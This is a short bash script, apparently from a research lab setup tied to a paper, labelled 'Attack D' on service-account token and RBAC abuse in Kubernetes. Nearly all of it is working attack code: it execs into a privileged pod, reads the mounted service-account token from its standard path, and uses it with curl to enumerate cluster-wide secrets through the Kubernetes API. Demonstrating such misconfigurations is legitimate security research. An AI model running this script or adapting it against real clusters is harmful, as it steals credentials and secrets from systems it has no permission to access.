#!/bin/bash
# Attack D — Service-account token / RBAC abuse (paper §3.6, enabled by M2).
# Uses the over-privileged (cluster-admin) service-account token mounted in the
# privileged pod to enumerate cluster-wide secrets through the Kubernetes API.
set -euo pipefail

echo "[Attack D] Enumerating cluster-wide secrets with the overprivileged-sa token ..."
kubectl exec -n attacker deploy/attacker-privileged -- sh -c '
  TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
  CA=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
  curl -s --cacert "$CA" -H "Authorization: Bearer $TOKEN" \
    https://kubernetes.default.svc/api/v1/secrets?limit=20 | head -c 3000
  echo
'
